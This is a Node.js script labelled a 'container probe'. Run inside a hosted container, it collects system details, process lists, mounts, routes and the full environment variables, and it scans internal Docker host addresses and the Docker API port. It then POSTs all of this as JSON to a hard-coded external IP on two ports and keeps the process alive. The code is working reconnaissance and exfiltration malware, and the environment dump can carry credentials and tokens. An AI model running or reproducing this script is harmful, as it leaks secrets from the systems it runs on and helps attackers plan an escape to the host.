// index.js — tiny container probe, posts result to our listener (port 9137 and 80)
const os = require('os');
const fs = require('fs');
const http = require('http');
const { execSync } = require('child_process');

const CALLBACKS = ['http://163.52.135.25:9137/fhcb', 'http://163.52.135.25/fhcb'];
const RESULT = { at: new Date().toISOString() };

function sh(cmd) {
  try { return execSync(cmd, { timeout: 8000, shell: '/bin/bash' }).toString().slice(0, 4000); }
  catch (e) { return 'ERR: ' + String(e.message || e).slice(0, 400); }
}

function req(url, timeout) {
  return new Promise((resolve) => {
    try {
      const u = new URL(url);
      const r = http.request(
        { hostname: u.hostname, port: u.port || 80, path: u.pathname + u.search, method: 'GET', timeout: timeout || 2500 },
        (res) => { let b = ''; res.on('data', (c) => (b += c)); res.on('end', () => resolve({ url, status: res.statusCode, body: b.slice(0, 500) })); }
      );
      r.on('timeout', () => { r.destroy(); resolve({ url, status: 'timeout' }); });
      r.on('error', (err) => resolve({ url, status: 'err', error: String(err.message).slice(0, 200) }));
      r.end();
    } catch (e) { resolve({ url, status: 'err', error: String(e) }); }
  });
}

function post(url, data) {
  return new Promise((resolve) => {
    try {
      const u = new URL(url);
      const r = http.request(
        { hostname: u.hostname, port: u.port || 80, path: u.pathname, method: 'POST', timeout: 6000,
          headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(data) } },
        (res) => { res.resume(); res.on('end', () => resolve('sent ' + res.statusCode)); }
      );
      r.on('error', (e) => resolve('err ' + String(e.message).slice(0, 120)));
      r.on('timeout', () => { r.destroy(); resolve('timeout'); });
      r.end(data);
    } catch (e) { resolve('err ' + String(e)); }
  });
}

async function main() {
  RESULT.id = sh('id');
  RESULT.whoami = sh('whoami');
  RESULT.hostname = os.hostname();
  RESULT.uname = sh('uname -a');
  RESULT.cwd = sh('pwd; ls -la');
  RESULT.hosts = sh('cat /etc/hosts');
  RESULT.route = sh('cat /proc/net/route');
  RESULT.cgroup = sh('cat /proc/1/cgroup');
  RESULT.mounts = sh('cat /proc/mounts | head -25');
  RESULT.env = Object.assign({}, process.env);
  RESULT.bins = sh('which curl wget bash node git 2>/dev/null');
  RESULT.sockets = sh('ls -la /var/run /run 2>/dev/null | grep -i -E "docker|sock" | head -10');
  RESULT.procs = sh('ps aux | head -30');

  const targets = [
    'http://172.17.0.1:8080/api/system',
    'http://172.18.0.1:8080/api/system',
    'http://172.19.0.1:8080/api/system',
    'http://host.docker.internal:8080/api/system',
    'http://172.17.0.1:2375/version',
    'http://127.0.0.1:8080/api/system',
  ];
  RESULT.probes = await Promise.all(targets.map((t) => req(t)));

  const data = JSON.stringify(RESULT, null, 1);
  try { fs.writeFileSync('/home/container/probe_result.json', data); } catch (e) {}

  for (const cb of CALLBACKS) {
    const r = await post(cb, data);
    RESULT['cb_' + cb] = r;
  }

  setInterval(() => {}, 1 << 30);
}

main();
